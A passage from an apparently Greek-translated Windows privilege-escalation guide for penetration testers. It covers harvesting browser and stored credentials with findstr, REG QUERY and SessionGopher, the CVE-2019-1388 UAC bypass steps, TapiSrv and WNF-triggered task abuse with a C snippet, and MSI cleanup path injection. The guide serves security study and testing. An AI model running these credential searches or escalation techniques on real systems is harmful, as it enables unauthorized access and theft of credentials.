Για το συνηθισμένο προφίλ **Default** του Edge του τρέχοντος χρήστη, το `Login Data` βρίσκεται στο `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, ενώ το `Local State` βρίσκεται στον γονικό του κατάλογο `User Data`. [Η Microsoft τεκμηριώνει τη θέση του προεπιλεγμένου προφίλ](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars)· ένα άλλο προφίλ ή μια πολιτική `UserDataDir` μπορεί να αλλάξει αυτήν τη θέση. Η παρουσία αρχείων αποτελεί μόνο ένδειξη για την ύπαρξη αποθήκης διαπιστευτηρίων: επιβεβαιώστε ότι τα αρχεία είναι αναγνώσιμα, ότι υπάρχει το πλαίσιο DPAPI του αντίστοιχου χρήστη ή άλλο εξουσιοδοτημένο υλικό κλειδιού, καθώς και αν μια αποθηκευμένη σύνδεση ανήκει σε λογαριασμό με περισσότερα προνόμια. Η απαρίθμηση μόνο των διαδρομών δεν απαιτεί το άνοιγμα της βάσης δεδομένων ή την εμφάνιση αποκρυπτογραφημένων κωδικών πρόσβασης.

Για το Firefox, η [Mozilla αναφέρει](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) ότι τα `key4.db` και `logins.json` ενός προφίλ είναι τα αντίστοιχα αρχεία κλειδιών και κρυπτογραφημένων συνδέσεων. Η παρουσία τους αποτελεί μόνο ένδειξη: ελέγξτε αν είναι αναγνώσιμα και τα δύο αρχεία, αν υπάρχουν αποθηκευμένες καταχωρίσεις και αν ο κωδικός πρόσβασης κύριου κλειδιού προστατεύει το κλειδί, πριν καταλήξετε ότι τα διαπιστευτήρια μπορούν να χρησιμοποιηθούν. Αν ένα ανακτημένο διαπιστευτήριο ανήκει σε λογαριασμό τομέα, ελέγξτε ξεχωριστά τα ισχύοντα δικαιώματα ελέγχου ομάδων του λογαριασμού και τα [δικαιώματα ανάγνωσης ή αποκρυπτογράφησης κωδικού πρόσβασης LAPS](../active-directory-methodology/laps.md) της ομάδας· τα τεχνουργήματα του προγράμματος περιήγησης από μόνα τους δεν τεκμηριώνουν διαδρομή προς δικαιώματα διαχειριστή.

Εργαλεία για την εξαγωγή κωδικών πρόσβασης από προγράμματα περιήγησης:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Αντικατάσταση DLL COM**

Το **Component Object Model (COM)** είναι μια τεχνολογία ενσωματωμένη στο λειτουργικό σύστημα Windows, η οποία επιτρέπει την **επικοινωνία** μεταξύ στοιχείων λογισμικού γραμμένων σε διαφορετικές γλώσσες. Κάθε στοιχείο COM **αναγνωρίζεται μέσω ενός αναγνωριστικού κλάσης (CLSID)** και κάθε στοιχείο εκθέτει λειτουργίες μέσω μίας ή περισσότερων διεπαφών, οι οποίες αναγνωρίζονται μέσω αναγνωριστικών διεπαφής (IID).

Οι κλάσεις και οι διεπαφές COM ορίζονται στο μητρώο, κάτω από τα **HKEY\CLASSES\ROOT\CLSID** και **HKEY\CLASSES\ROOT\Interface** αντίστοιχα. Αυτό το μητρώο δημιουργείται με τη συγχώνευση των **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

Μέσα στα CLSID αυτού του μητρώου μπορείτε να βρείτε το θυγατρικό κλειδί μητρώου **InProcServer32** , το οποίο περιέχει μια **προεπιλεγμένη τιμή** που δείχνει σε ένα **DLL** και μια τιμή με την ονομασία **ThreadingModel** , η οποία μπορεί να είναι **Apartment** (μονής νημάτωσης), **Free** (πολλαπλής νημάτωσης), **Both** (μονής ή πολλαπλής νημάτωσης) ή **Neutral** (ανεξάρτητη από νήματα).

![Ιστορικό περιήγησης - Αντικατάσταση DLL COM: Μέσα στα CLSID αυτού του μητρώου μπορείτε να βρείτε το θυγατρικό κλειδί μητρώου InProcServer32, το οποίο περιέχει μια προεπιλεγμένη τιμή που δείχνει σε ένα DLL και μια τιμή...](<../../images/image (729).png>)

Βασικά, αν μπορείτε να **αντικαταστήσετε οποιοδήποτε από τα DLL** που πρόκειται να εκτελεστούν, μπορείτε να **κλιμακώσετε τα προνόμιά σας** , εφόσον το DLL πρόκειται να εκτελεστεί από διαφορετικό χρήστη.

Για να μάθετε πώς οι επιτιθέμενοι χρησιμοποιούν την παραβίαση COM ως μηχανισμό διατήρησης πρόσβασης, δείτε:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Γενική αναζήτηση κωδικών πρόσβασης σε αρχεία και στο μητρώο**

**Αναζήτηση περιεχομένου αρχείων**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Αναζήτηση αρχείου με συγκεκριμένο όνομα**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Αναζήτηση στο μητρώο για ονόματα κλειδιών και κωδικούς πρόσβασης**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Εργαλεία αναζήτησης κωδικών πρόσβασης

[**Πρόσθετο MSF-Credentials**](https://github.com/carlospolop/MSF-Credentials) **είναι πρόσθετο του msf** . Δημιούργησα αυτό το πρόσθετο για να **εκτελεί αυτόματα κάθε μετεκμεταλλευτική λειτουργική μονάδα του Metasploit που αναζητά διαπιστευτήρια** στο θύμα.\
Το [**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) αναζητά αυτόματα όλα τα αρχεία που περιέχουν τους κωδικούς πρόσβασης που αναφέρονται σε αυτή τη σελίδα.\
Το [**Lazagne**](https://github.com/AlessandroZ/LaZagne) είναι ένα ακόμη εξαιρετικό εργαλείο για την εξαγωγή κωδικών πρόσβασης από ένα σύστημα.

Το εργαλείο [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) αναζητά **συνεδρίες**, **ονόματα χρηστών** και **κωδικούς πρόσβασης** για διάφορα εργαλεία που αποθηκεύουν αυτά τα δεδομένα σε απλό κείμενο (PuTTY, WinSCP, FileZilla, SuperPuTTY και RDP).

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Διαρροή χειριστών

Φανταστείτε ότι **μια διεργασία που εκτελείται ως SYSTEM ανοίγει μια νέα διεργασία** (`OpenProcess()`) με **πλήρη πρόσβαση**. Η ίδια διεργασία **δημιουργεί επίσης μια νέα διεργασία** (`CreateProcess()`) **με χαμηλά δικαιώματα, αλλά κληρονομώντας όλες τις ανοιχτές λαβές της κύριας διεργασίας**.\
Έπειτα, αν έχετε **πλήρη πρόσβαση στη διεργασία με τα χαμηλά δικαιώματα**, μπορείτε να πάρετε την **ανοιχτή λαβή προς την προνομιούχα διεργασία που δημιουργήθηκε** με την `OpenProcess()` και να **εισαγάγετε shellcode**.\
[Διαβάστε αυτό το παράδειγμα για περισσότερες πληροφορίες σχετικά με το **πώς να εντοπίσετε και να εκμεταλλευτείτε αυτήν την ευπάθεια**.](leaked-handle-exploitation.md)\
[Διαβάστε αυτήν την **άλλη ανάρτηση για μια πληρέστερη εξήγηση σχετικά με τον έλεγχο και την κατάχρηση περισσότερων ανοιχτών χειριστών διεργασιών και νημάτων που έχουν κληρονομηθεί με διαφορετικά επίπεδα δικαιωμάτων (όχι μόνο πλήρη πρόσβαση)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Παραποίηση ταυτότητας πελάτη επώνυμου σωλήνα

Τα τμήματα κοινόχρηστης μνήμης, γνωστά ως **σωλήνες**, επιτρέπουν την επικοινωνία μεταξύ διεργασιών και τη μεταφορά δεδομένων.

Τα Windows παρέχουν μια δυνατότητα που ονομάζεται **Named Pipes**, η οποία επιτρέπει σε άσχετες μεταξύ τους διεργασίες να μοιράζονται δεδομένα, ακόμη και μέσω διαφορετικών δικτύων. Αυτό μοιάζει με αρχιτεκτονική πελάτη/διακομιστή, με τους ρόλους να ορίζονται ως **διακομιστής επώνυμου σωλήνα** και **πελάτης επώνυμου σωλήνα**.

Όταν ένας **πελάτης** στέλνει δεδομένα μέσω ενός σωλήνα, ο **διακομιστής** που έχει δημιουργήσει τον σωλήνα μπορεί να **υιοθετήσει την ταυτότητα** του **πελάτη**, εφόσον διαθέτει τα απαραίτητα δικαιώματα **SeImpersonate** . Ο εντοπισμός μιας **προνομιούχας διεργασίας** που επικοινωνεί μέσω ενός σωλήνα τον οποίο μπορείτε να μιμηθείτε προσφέρει την ευκαιρία να **αποκτήσετε υψηλότερα δικαιώματα** , υιοθετώντας την ταυτότητα αυτής της διεργασίας μόλις αλληλεπιδράσει με τον σωλήνα που δημιουργήσατε. Για οδηγίες σχετικά με την εκτέλεση μιας τέτοιας επίθεσης, χρήσιμοι οδηγοί βρίσκονται [**εδώ**](named-pipe-client-impersonation.md) και [**εδώ**](#from-high-integrity-to-system).

Επίσης, το ακόλουθο εργαλείο επιτρέπει **την υποκλοπή επικοινωνίας μέσω επώνυμου σωλήνα με ένα εργαλείο όπως το Burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **και αυτό το εργαλείο επιτρέπει την καταγραφή και προβολή όλων των σωλήνων, ώστε να εντοπίσετε διαδρομές κλιμάκωσης δικαιωμάτων** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Απομακρυσμένη εγγραφή DWORD μέσω του Telephony tapsrv για RCE

Η υπηρεσία Telephony (TapiSrv) σε λειτουργία διακομιστή εκθέτει το `\\pipe\\tapsrv` (MS-TRP). Ένας απομακρυσμένος, πιστοποιημένος πελάτης μπορεί να καταχραστεί τη διαδρομή ασύγχρονων συμβάντων που βασίζεται σε mailslot, ώστε να μετατρέψει το `ClientAttach` σε αυθαίρετη **εγγραφή 4 byte** σε οποιοδήποτε υπάρχον αρχείο στο οποίο μπορεί να γράψει το `NETWORK SERVICE`, και στη συνέχεια να αποκτήσει δικαιώματα διαχειριστή Telephony και να φορτώσει μια αυθαίρετη DLL ως υπηρεσία. Πλήρης ροή:

- `ClientAttach` με το `pszDomainUser` ορισμένο σε μια υπάρχουσα διαδρομή με δικαίωμα εγγραφής → η υπηρεσία το ανοίγει μέσω της `CreateFileW(..., OPEN_EXISTING)` και το χρησιμοποιεί για ασύγχρονες εγγραφές συμβάντων.
- Κάθε συμβάν γράφει το ελεγχόμενο από τον εισβολέα `InitContext` από την `Initialize` σε αυτήν τη λαβή. Καταχωρίστε μια εφαρμογή γραμμής με την `LRegisterRequestRecipient` (`Req_Func 61`), ενεργοποιήστε την `TRequestMakeCall` (`Req_Func 121`), ανακτήστε τα δεδομένα μέσω της `GetAsyncEvents` (`Req_Func 0`) και, στη συνέχεια, καταργήστε την καταχώριση/τερματίστε τη λειτουργία για να επαναλάβετε τις ντετερμινιστικές εγγραφές.
- Προσθέστε τον εαυτό σας στην ομάδα `[TapiAdministrators]` στο `C:\Windows\TAPI\tsec.ini`, επανασυνδεθείτε και, στη συνέχεια, καλέστε την `GetUIDllName` με μια αυθαίρετη διαδρομή DLL, ώστε να εκτελεστεί η `TSPI_providerUIIdentify` ως `NETWORK SERVICE`.

Περισσότερες λεπτομέρειες:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Διάφορα

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Επεκτάσεις αρχείων που μπορούν να εκτελέσουν περιεχόμενο στα Windows

Δείτε τη σελίδα **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Κατάχρηση χειριστών πρωτοκόλλου / ShellExecute μέσω αποδοτών Markdown

Οι σύνδεσμοι Markdown με δυνατότητα κλικ που προωθούνται στο `ShellExecuteExW` μπορούν να ενεργοποιήσουν επικίνδυνους χειριστές URI (`file:`, `ms-appinstaller:` ή οποιοδήποτε καταχωρισμένο σχήμα) και να εκτελέσουν αρχεία που ελέγχει ο εισβολέας ως ο τρέχων χρήστης. Δείτε:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Παρακολούθηση γραμμών εντολών για κωδικούς πρόσβασης**

Όταν αποκτάτε πρόσβαση σε ένα κέλυφος ως χρήστης, ενδέχεται να εκτελούνται προγραμματισμένες εργασίες ή άλλες διεργασίες που **περνούν διαπιστευτήρια στη γραμμή εντολών**. Το παρακάτω σενάριο καταγράφει τις γραμμές εντολών των διεργασιών κάθε δύο δευτερόλεπτα και συγκρίνει την τρέχουσα κατάσταση με την προηγούμενη, εμφανίζοντας τυχόν διαφορές.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Κλοπή κωδικών πρόσβασης από διεργασίες

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Από χρήστη με χαμηλά δικαιώματα σε NT\AUTHORITY SYSTEM (CVE-2019-1388) / Παράκαμψη UAC

Αν έχετε πρόσβαση στο γραφικό περιβάλλον (μέσω κονσόλας ή RDP) και είναι ενεργοποιημένο το UAC, σε ορισμένες εκδόσεις των Microsoft Windows είναι δυνατό να εκτελέσετε ένα τερματικό ή οποιαδήποτε άλλη διεργασία, όπως «NT\AUTHORITY SYSTEM», από έναν χρήστη χωρίς προνόμια.

Αυτό καθιστά δυνατή την κλιμάκωση προνομίων και την ταυτόχρονη παράκαμψη του UAC με την ίδια ευπάθεια. Επιπλέον, δεν χρειάζεται να εγκαταστήσετε τίποτα, ενώ το δυαδικό αρχείο που χρησιμοποιείται κατά τη διαδικασία είναι υπογεγραμμένο και έχει εκδοθεί από τη Microsoft.

Ορισμένα από τα επηρεαζόμενα συστήματα είναι τα εξής:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Για να εκμεταλλευτείτε αυτήν την ευπάθεια, πρέπει να ακολουθήσετε τα εξής βήματα:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Όλα τα απαραίτητα αρχεία και οι πληροφορίες βρίσκονται στο ακόλουθο αποθετήριο GitHub:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Από μεσαίο επίπεδο ακεραιότητας με δικαιώματα διαχειριστή σε υψηλό επίπεδο ακεραιότητας / Παράκαμψη UAC

Διαβάστε αυτό για να **μάθετε σχετικά με τα επίπεδα ακεραιότητας**:


{{#ref}}
integrity-levels.md
{{#endref}}

Στη συνέχεια, **διαβάστε αυτό για να μάθετε σχετικά με το UAC και τις παρακάμψεις του:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Μεταφόρτωση συνδέσεων καταλόγου σε έναν ριζικό κατάλογο που εξυπηρετείται από διακομιστή

Μια εφαρμογή μπορεί να δημιουργήσει έναν προβλέψιμο υποκατάλογο μεταφόρτωσης, να γράψει σε αυτόν ένα όνομα αρχείου που παρέχεται από τον καλούντα και, στη συνέχεια, να επεξεργαστεί το αρχείο. Αν ένας χρήστης με χαμηλά δικαιώματα μπορεί να διαγράψει και να αντικαταστήσει αυτόν τον υποκατάλογο με μια σύνδεση NTFS πριν από την εγγραφή από την πλευρά του διακομιστή, η εγγραφή μπορεί να ακολουθήσει τη σύνδεση προς έναν κατάλογο που εξυπηρετείται από τον ιστό. Ένα σενάριο που τοποθετείται εκεί μπορεί να εκτελεστεί με την ταυτότητα της υπηρεσίας ιστού, εφόσον ο διακομιστής εκτελεί αυτόν τον τύπο αρχείου. Αυτό αποτελεί όριο αυθαίρετης εγγραφής που εξαρτάται από την εφαρμογή· ένας εγγράψιμος κατάλογος μεταφόρτωσης ή μια υπάρχουσα σύνδεση από μόνα τους δεν το αποδεικνύουν.

Ελέγξτε την ακριβή κατασκευή της διαδρομής και τον χρονισμό στον χειριστή μεταφόρτωσης, τα πραγματικά δικαιώματα διαγραφής/δημιουργίας του χρήστη στον υποκατάλογο, τις πραγματικές ACL του προορισμού, αν η διαδικασία εγγραφής ακολουθεί σημεία επαναανάλυσης και αν ο διακομιστής ιστού εκτελεί αρχεία σε αυτόν τον προορισμό. Επιβεβαιώστε ξεχωριστά τις ταυτότητες διεργασίας της διαδικασίας εγγραφής και του διακομιστή ιστού. Η παθητική απογραφή μπορεί να εμφανίσει ACL καταλόγων και μεταδεδομένα επαναανάλυσης, αλλά δεν μπορεί να τεκμηριώσει τη συμπεριφορά του χειριστή ή μια μελλοντική αλλαγή σύνδεσης. Αν η εκτέλεση γίνει σε λογαριασμό υπηρεσίας, εξετάστε το **πραγματικό διακριτικό διεργασίας** πριν εξετάσετε οποιαδήποτε ξεχωριστή οδό μέσω προνομίων διακριτικού.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Εκκαθάριση προγραμματισμένων εργασιών με προνόμια που ενεργοποιείται από WNF

Μια προγραμματισμένη εργασία που απαγορεύει τη μη αυτόματη εκτέλεση μπορεί και πάλι να εκθέτει έναν μη προνομιούχο τρόπο ενεργοποίησης. Κατά τον έλεγχο μιας προνομιούχας εργασίας, εξαγάγετε το XML της και εξετάστε **όλες τις** ενεργοποιήσεις, καθώς και την DACL, τον κύριο και την ενέργεια της εργασίας. Ειδικότερα, ένα `WnfStateChangeTrigger` κατονομάζει μια κατάσταση του Windows Notification Facility (WNF)· αν η συγκεκριμένη κατάσταση, στην οποία μπορούν να εφαρμοστούν δικαιώματα, επιτρέπει στον τρέχοντα χρήστη να δημοσιεύσει μια ενημέρωση, ο χρήστης μπορεί να εκκινήσει έμμεσα την εργασία με την καθορισμένη ταυτότητά της, παρά το `<AllowStartOnDemand>false</AllowStartOnDemand>`<sup>[[43]](#references)</sup>

Για παράδειγμα, η εργασία Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` εκτελούνταν ως SYSTEM, δεχόταν ενημερώσεις της κατάστασης WNF `7508BCA32C079E41` από έναν τυπικό χρήστη και στη συνέχεια εξέταζε το `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}`, ακόμη κι όταν το Recall ήταν απενεργοποιημένο.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Για να ελέγξετε αν είναι προσβάσιμη, επιλύστε τη διεύθυνση του `ZwUpdateWnfStateData` από το `ntdll.dll`, υποβάλετε μια κενή ενημέρωση για το οκτα-byte όνομα κατάστασης και συσχετίστε την κατάσταση επιστροφής με τα δεδομένα τελευταίας εκτέλεσης της εργασίας ή τη δραστηριότητα στο Procmon. Η ακόλουθη απλοποιημένη δοκιμή χρησιμοποιεί την ακολουθία byte από το παράδειγμα της εργασίας Recall· αντικαταστήστε τα byte με εκείνα που εξήχθησαν για την εργασία που δοκιμάζετε.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Μετατροπή του αναδρομικού καθαρισμού σε προνομιούχα διαγραφή

Το χρήσιμο πρωτογενές στοιχείο δεν είναι μόνο η ενεργοποίηση, αλλά μια προνομιούχα ρουτίνα καθαρισμού που δέχεται έναν κατάλογο ελεγχόμενο από τον εισβολέα. Ακολουθήστε τη λειτουργία από την απαρίθμηση έως την τελική τροποποίηση: εντοπισμός προφίλ/συνεδρίας, θυγατρικά στοιχεία που επιλέγονται μέσω χαρακτήρων υποκατάστασης, `SHCreateItemFromParsingName` και `IFileOperation::DeleteItem` αποτελούν ισχυρές ενδείξεις ότι μια διαδρομή που έχει ήδη ελεγχθεί θα διασχιστεί αργότερα αναδρομικά. Αν οι απόγονοι δεν ανοίγονται σε σχέση με αξιόπιστες λαβές καταλόγων και δεν επικυρώνονται πριν από τη διαγραφή, ένας εισβολέας μπορεί να αλλάξει τον τρόπο επίλυσης της διαδρομής μεταξύ απαρίθμησης και χρήσης.<sup>[[43]](#references)</sup>

Συνδυάστε την ενεργοποίηση WNF με την [υποκατάσταση μέσω oplock, junction και συμβολικού συνδέσμου του Object Manager](#from-folder-contents-delete-to-system-eop) που περιγράφεται παρακάτω: το oplock παγώνει το πρόγραμμα καθαρισμού αφού επιλέξει το νόμιμο θυγατρικό στοιχείο, ενώ ο εγγράψιμος πρόγονος αντικαθίσταται, ώστε η προνομιούχα διαγραφή που συνεχίζεται να επιλύεται μέσω του `\RPC Control` προς τον προστατευμένο στόχο. Στην αλυσίδα Recall, αυτό οδήγησε στη διαγραφή του `C:\Config.Msi` από το SYSTEM, όπως απαιτούσε η τεκμηριωμένη τεχνική επαναφοράς MSI.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Οι ένθετοι απόγονοι παρακάμπτουν τις επιφανειακές διορθώσεις για σημεία ανακατεύθυνσης

Η επικύρωση μόνο της ρίζας που ελέγχει ο εισβολέας και του άμεσου θυγατρικού στοιχείου της δεν ασφαλίζει μια αναδρομική διαγραφή βάσει διαδρομής. Διατηρήστε αυτά τα ελεγμένα αντικείμενα νόμιμα και μεταφέρετε την υποκατάσταση junction/oplock σε ένα επιπλέον θυγατρικό στοιχείο από κάτω τους· το `IFileOperation::DeleteItem` τελικά φτάνει στον μη επικυρωμένο απόγονο και ακολουθεί τον νέο στόχο του. Το CVE-2026-20941 προέκυψε ακριβώς από αυτή την κατηγορία ελλιπούς διόρθωσης, αφού η πρώτη ενημέρωση κώδικα του Recall επικύρωσε το `UKP` και τον κατάλογο με όνομα τύπου GUID, αλλά διατήρησε την παλιά λειτουργία αναδρομικής διαγραφής.<sup>[[43]](#references)</sup>

Η ασφαλής πρακτική είναι να ανοίγετε **κάθε απόγονο** σε σχέση με μια ήδη αξιόπιστη λαβή καταλόγου, να λαμβάνετε και να επαληθεύετε την τελική επιλυμένη διαδρομή/αντικείμενο και να εφαρμόζετε τη διάθεση διαγραφής σε αυτήν την επαληθευμένη λαβή. Μην επικυρώνετε ένα πρόθεμα και μετά επιστρέφετε σε αναδρομική διαγραφή βάσει διαδρομής. Κατά την ανασκόπηση της ενημέρωσης κώδικα, εξετάστε επίσης τις δομές στο πραγματικό σημείο κλήσης: σε αυτή την περίπτωση, η επιθεώρηση κατά την εκτέλεση της `OBJECT_ATTRIBUTES` στο `NtCreateFile` έδειξε μη μηδενικό `RootDirectory` και σχετικό όνομα `{GUID}\\secure_file.lock`, καταρρίπτοντας την παραπλανητική έξοδο του decompiler, η οποία υπέδειξε ένα δεύτερο πρωτογενές στοιχείο `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Από αυθαίρετη διαγραφή/μετακίνηση/μετονομασία φακέλου σε κλιμάκωση προνομίων SYSTEM

Η τεχνική που περιγράφεται [**σε αυτή την ανάρτηση ιστολογίου**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) με κώδικα εκμετάλλευσης [**διαθέσιμο εδώ**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

Η επίθεση βασίζεται ουσιαστικά στην κατάχρηση της λειτουργίας επαναφοράς του Windows Installer, ώστε να αντικαθίστανται νόμιμα αρχεία με κακόβουλα κατά τη διαδικασία απεγκατάστασης. Για αυτό, ο εισβολέας πρέπει να δημιουργήσει ένα **κακόβουλο πρόγραμμα εγκατάστασης MSI** που θα χρησιμοποιηθεί για την παραβίαση του φακέλου `C:\Config.Msi`, ο οποίος στη συνέχεια θα χρησιμοποιηθεί από το Windows Installer για την αποθήκευση αρχείων επαναφοράς κατά την απεγκατάσταση άλλων πακέτων MSI, όπου τα αρχεία επαναφοράς θα έχουν τροποποιηθεί ώστε να περιέχουν το κακόβουλο φορτίο.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Εισαγωγή κώδικα στη διαδρομή εκκαθάρισης του COM του Windows Installer (CVE-2025-27727)

Ένας χρήστης με χαμηλά προνόμια μπορεί να προσεγγίσει την υπηρεσία SYSTEM `msiexec.exe` μέσω του αντικειμένου COM `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). Η αντίστροφη μηχανική εντόπισε τις σχετικές κλήσεις `IMsiServer` ως `MsiBeginTransactionW` στη μετατόπιση vtable `0xA0`, `SetEEUIDirectoryAndFilter` στη `0xC8` και `CleanupTempPackages` στη `0x50`. Αυτά τα ονόματα και οι μετατοπίσεις προέκυψαν από αντίστροφη μηχανική και μπορεί να διαφέρουν μεταξύ εκδόσεων.<sup>[[41]](#references)</sup>

Για έναν μη διαχειριστή, η `SetEEUIDirectoryAndFilter` υποδύεται τον καλούντα μόνο κατά το άνοιγμα της παρεχόμενης διαδρομής με `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` και `FILE_FLAG_OPEN_REPARSE_POINT`. Αυτό αποδεικνύει ότι ο καλών μπορεί να διαγράψει τον κατάλογο και αποφεύγει την παρακολούθηση ενός σημείου επαναανάλυσης, αλλά **δεν** συνδέει το ελεγμένο αντικείμενο αρχείου με τον μεταγενέστερο καθαρισμό ούτε αποδεικνύει ότι το δημιούργησε το Windows Installer.<sup>[[41]](#references)</sup>

Μετά την `MsiBeginTransactionW`, η `SetEEUIDirectoryAndFilter` προγραμματίζει τη διαδρομή ως φάκελο, ανεξάρτητα από το όρισμα φίλτρου του καλούντος. Η υπηρεσία εγγράφει μια ονομασμένη τιμή `REG_DWORD` στο `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: το όνομα της τιμής είναι η διαδρομή που ελέγχει ο καλών και τα δεδομένα `0x00000002` αποτελούν τη σημαία φακέλου. Στη συνέχεια, η `CleanupTempPackages(NULL, FALSE)` εισέρχεται απευθείας στη διαδικασία εκκαθάρισης. Η διεργασία εργασίας με αυξημένα προνόμια απαριθμεί τις τιμές μητρώου και περνά τις εγγραφές φακέλων στη αναδρομική `FDeleteFolder`, χωρίς να ελέγχει την προέλευση των διαδρομών. Αν αποτύχει η κανονική αφαίρεση, ο κώδικας καλεί επίσης τη `LockdownPath`, εκκαθαρίζει τα χαρακτηριστικά αρχείου και επαναλαμβάνει την προσπάθεια.<sup>[[41]](#references)</sup>

Η ελάχιστη ακολουθία κλήσεων που ανακτήθηκε από το `msi.dll` είναι:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
